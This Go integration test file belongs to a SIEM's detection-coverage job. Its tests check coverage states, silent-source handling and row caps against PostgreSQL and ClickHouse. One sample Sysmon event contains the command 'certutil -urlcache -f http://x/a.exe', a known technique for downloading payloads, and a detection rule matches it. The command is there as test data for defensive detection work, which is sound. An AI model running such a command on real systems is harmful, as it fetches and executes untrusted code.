//go:build integration

package coverage_test

import (
	"context"
	"log/slog"
	"slices"
	"strings"
	"testing"
	"time"

	"github.com/jackc/pgx/v5"
	"github.com/jackc/pgx/v5/pgxpool"
	"github.com/prometheus/client_golang/prometheus"

	"github.com/duongbui234/siem-go/internal/coverage"
	"github.com/duongbui234/siem-go/internal/lease"
	"github.com/duongbui234/siem-go/internal/platform/testkit"
	"github.com/duongbui234/siem-go/internal/query"
	"github.com/duongbui234/siem-go/internal/storage"
	"github.com/duongbui234/siem-go/internal/storage/chquery"
	"github.com/duongbui234/siem-go/internal/storage/chquery/chtest"
)

// Seam: việc field-seen đúng như vòng việc nền của jobs chạy nó (siem_app ghi PostgreSQL, siem_reader đọc ClickHouse),
// rồi trang đọc bằng siem_api và tính bằng Compute.

// bench là một database PostgreSQL đã migrate và một kho ClickHouse riêng.
type bench struct {
	admin, app, api *pgxpool.Pool
	events          string // database ClickHouse
	warehouse       warehouse
}

// warehouse cài coverage.Warehouse trên storage.Events, như app làm.
type warehouse struct{ *storage.Events }

// FieldsSeen đổi nhóm của kho sang kiểu của coverage.
func (w warehouse) FieldsSeen(ctx context.Context, ingest query.TimeRange) ([]coverage.Group, error) {
	groups, err := w.Events.FieldsSeen(ctx, ingest)
	if err != nil {
		return nil, err
	}
	out := make([]coverage.Group, len(groups))
	for i, g := range groups {
		out[i] = coverage.Group(g)
	}
	return out, nil
}

// newBench dựng hai kho và ba pool.
func newBench(t *testing.T) *bench {
	t.Helper()
	b := &bench{events: chtest.Database(t)}
	dsn := testkit.MigratedPostgres(t)
	for pool, from := range map[**pgxpool.Pool]string{
		&b.admin: dsn.Reveal(),
		&b.app:   testkit.PostgresDSNAs(t, dsn, "siem_app", testkit.PostgresServicePassword).Reveal(),
		&b.api:   testkit.PostgresDSNAs(t, dsn, "siem_api", testkit.PostgresServicePassword).Reveal(),
	} {
		cfg, err := pgxpool.ParseConfig(from)
		if err != nil {
			t.Fatalf("DSN: %v", err)
		}
		if pool == &b.app {
			cfg.ConnConfig.DefaultQueryExecMode = pgx.QueryExecModeExec // như pool của jobs
		}
		p, err := pgxpool.NewWithConfig(t.Context(), cfg)
		if err != nil {
			t.Fatalf("pool: %v", err)
		}
		t.Cleanup(p.Close)
		*pool = p
	}
	client, err := chquery.OpenLazy(chtest.Config(b.events, "siem_reader"))
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { _ = client.Close() })
	b.warehouse = warehouse{storage.NewEvents(client)}
	return b
}

// exec chạy một câu PostgreSQL bằng tài khoản quản trị.
func (b *bench) exec(t *testing.T, sql string, args ...any) {
	t.Helper()
	if _, err := b.admin.Exec(t.Context(), sql, args...); err != nil {
		t.Fatalf("%s: %v", sql, err)
	}
}

// put chèn một sự kiện Windows vừa vào kho một phút rưỡi trước.
func (b *bench) put(t *testing.T, class, fields, unmapped string) {
	t.Helper()
	testkit.ClickHouseExec(t, "INSERT INTO "+b.events+".events (source_id, parser, time, received_at, expires_at, ingest_time, class_uid, process_cmd_line, unmapped_json) "+
		"SELECT 'win', 'windows', now64(3), now64(3), now() + 864000, now64(3) - INTERVAL 90 SECOND, "+class+", "+fields+", '"+unmapped+"'")
}

// markFrom đặt mốc của việc về minutes phút trước, để một lượt đọc tới bây giờ thay vì đi từ 24 giờ trước, mỗi lượt một
// giờ.
func (b *bench) markFrom(t *testing.T, minutes int) {
	t.Helper()
	report := coverage.Report{Until: time.Now().Add(-time.Duration(minutes) * time.Minute)}
	if err := lease.Record(t.Context(), b.app, coverage.JobName, 5*time.Minute, lease.Outcome{Report: report}, nil); err != nil {
		t.Fatal(err)
	}
}

// run chạy một lượt của job trong một vòng việc nền thật, rồi trả trạng thái đã ghi.
func (b *bench) run(t *testing.T, job lease.Job) lease.Status {
	t.Helper()
	b.exec(t, "UPDATE siem.job_state SET next_run_at = now(), started_at = NULL, crashes = 0 WHERE job = $1", job.Name)
	done, once := make(chan error, 1), false
	run := job.Run
	job.Run = func(ctx context.Context, h *lease.Held) (lease.Outcome, error) {
		if once {
			<-ctx.Done()
			return lease.Outcome{}, ctx.Err()
		}
		once = true
		out, err := run(ctx, h)
		done <- err
		return out, err
	}
	r, err := lease.NewRunner(lease.RunnerConfig{DB: b.app, Owner: "test", Reclaim: true, Jobs: []lease.Job{job}, Log: slog.New(slog.DiscardHandler)}, prometheus.NewRegistry())
	if err != nil {
		t.Fatal(err)
	}
	ctx, cancel := context.WithTimeout(t.Context(), 30*time.Second)
	defer cancel()
	stopped := make(chan error, 1)
	go func() { stopped <- r.Run(ctx) }()
	select {
	case err = <-done:
	case <-ctx.Done():
		t.Fatalf("lượt %s không xong trong 30 giây", job.Name)
	}
	cancel()
	if stopErr := <-stopped; stopErr != nil {
		t.Fatalf("Run: %v", stopErr)
	}
	if err != nil {
		t.Fatalf("%s: %v", job.Name, err)
	}
	s, err := lease.ReadStatus(t.Context(), b.admin, job.Name)
	if err != nil {
		t.Fatal(err)
	}
	return s
}

// job dựng việc field-seen của bench với trần dòng maxRows.
func (b *bench) job(t *testing.T, maxRows int) lease.Job {
	t.Helper()
	job, err := coverage.Job(coverage.JobConfig{DB: b.app, Warehouse: b.warehouse, MaxRows: maxRows, Metrics: prometheus.NewRegistry()})
	if err != nil {
		t.Fatal(err)
	}
	return job
}

// recent đọc bảng bằng tài khoản của api.
func (b *bench) recent(t *testing.T) []coverage.Group {
	t.Helper()
	groups, err := coverage.Recent(t.Context(), b.api)
	if err != nil {
		t.Fatal(err)
	}
	return groups
}

// TestCoverage_SilentSource: nguồn Windows gửi thì kỹ thuật có phủ và kênh hiện lần cuối thấy; nó im quá 24 giờ thì kỹ
// thuật thành "có luật, không có dữ liệu"; dòng quá bảy ngày bị xoá ở lượt sau. api chỉ đọc được bảng, không ghi.
func TestCoverage_SilentSource(t *testing.T) {
	t.Parallel()
	b := newBench(t)
	b.put(t, "1007", "'certutil -urlcache -f http://x/a.exe'", `{"Channel":"`+sysmon+`","EventID":"1"}`)
	b.markFrom(t, 10)
	s := b.run(t, b.job(t, 0))
	report, ok := lease.ReportOf[coverage.Report](s)
	if !ok || report.Rows == 0 || report.Skipped != 0 || time.Since(report.Until) > 2*time.Minute || len(s.Problems) != 0 {
		t.Fatalf("report = %+v ok=%v problems=%v, muốn đọc tới gần bây giờ, có dòng, không sự cố", report, ok, s.Problems)
	}
	rules := []coverage.Rule{rule(t, "certutil",
		`class_uid=1007 unmapped.Channel="`+sysmon+`" process.cmd_line CONTAINS urlcache`, []string{"T1105"}, nil)}
	grid := coverage.Compute(table(), rules, b.recent(t))
	if got := states(grid)["T1105"]; got != coverage.Covered {
		t.Errorf("lúc nguồn đang gửi: T1105 = %q, muốn %q", got, coverage.Covered)
	}
	if len(grid.Channels) != 1 || grid.Channels[0].LastSeen.IsZero() {
		t.Errorf("kênh = %+v, muốn kênh Sysmon có lần cuối thấy", grid.Channels)
	}

	b.exec(t, "UPDATE siem.field_seen SET last_seen = now() - interval '25 hours'")
	grid = coverage.Compute(table(), rules, b.recent(t))
	if got := states(grid)["T1105"]; got != coverage.NoData {
		t.Errorf("sau khi nguồn im: T1105 = %q, muốn %q", got, coverage.NoData)
	}
	if len(grid.Channels) != 1 || !grid.Channels[0].LastSeen.IsZero() {
		t.Errorf("kênh = %+v, muốn kênh Sysmon không thấy", grid.Channels)
	}

	b.exec(t, "UPDATE siem.field_seen SET last_seen = now() - interval '8 days'")
	b.markFrom(t, 1)
	if report, _ := lease.ReportOf[coverage.Report](b.run(t, b.job(t, 0))); report.Rows != 0 {
		t.Errorf("còn %d dòng quá bảy ngày, muốn 0", report.Rows)
	}
	if _, err := b.api.Exec(t.Context(), "DELETE FROM siem.field_seen"); err == nil {
		t.Error("siem_api xoá được field_seen, muốn chỉ đọc")
	}
}

// TestFieldSeen_Caps_T86: khoá của người gửi log không làm hỏng việc hay phình bảng: khoá có byte NUL hay quá dài bị bỏ,
// bảng tới trần thì không thêm dòng mới, mở sự cố, và dòng đã có vẫn được đẩy giờ (T-86).
func TestFieldSeen_Caps_T86(t *testing.T) {
	t.Parallel()
	b := newBench(t)
	long := strings.Repeat("k", 200)
	b.put(t, "0", "''", `{"a\\u0000b":"1","`+long+`":"1","x1":"1"}`)
	b.markFrom(t, 10)
	s := b.run(t, b.job(t, 3))
	groups := b.recent(t)
	if len(groups) != 1 || !slices.Equal(groups[0].Fields, []string{"unmapped.x1"}) {
		t.Fatalf("nhóm = %+v, muốn đúng unmapped.x1: khoá NUL và khoá dài bị bỏ", groups)
	}
	if len(s.Problems) != 0 {
		t.Errorf("sự cố = %v, muốn không: chưa tới trần", s.Problems)
	}

	before := groups[0].LastSeen
	b.put(t, "0", "''", `{"x1":"1","x2":"1","x3":"1","x4":"1","x5":"1"}`)
	b.markFrom(t, 10)
	s = b.run(t, b.job(t, 3))
	report, _ := lease.ReportOf[coverage.Report](s)
	if report.Rows != 3 || report.Skipped != 2 {
		t.Errorf("report = %+v, muốn 3 dòng và bỏ 2", report)
	}
	if len(s.Problems) != 1 || s.Problems[0].Key != "field-seen-full" || !strings.Contains(s.Problems[0].Text, "3 dòng") {
		t.Errorf("sự cố = %+v, muốn field-seen-full", s.Problems)
	}
	after := b.recent(t)
	if len(after) != 1 || len(after[0].Fields) != 3 || !after[0].LastSeen.After(before) {
		t.Errorf("nhóm = %+v, muốn 3 trường và giờ mới hơn %s", after, before)
	}
}
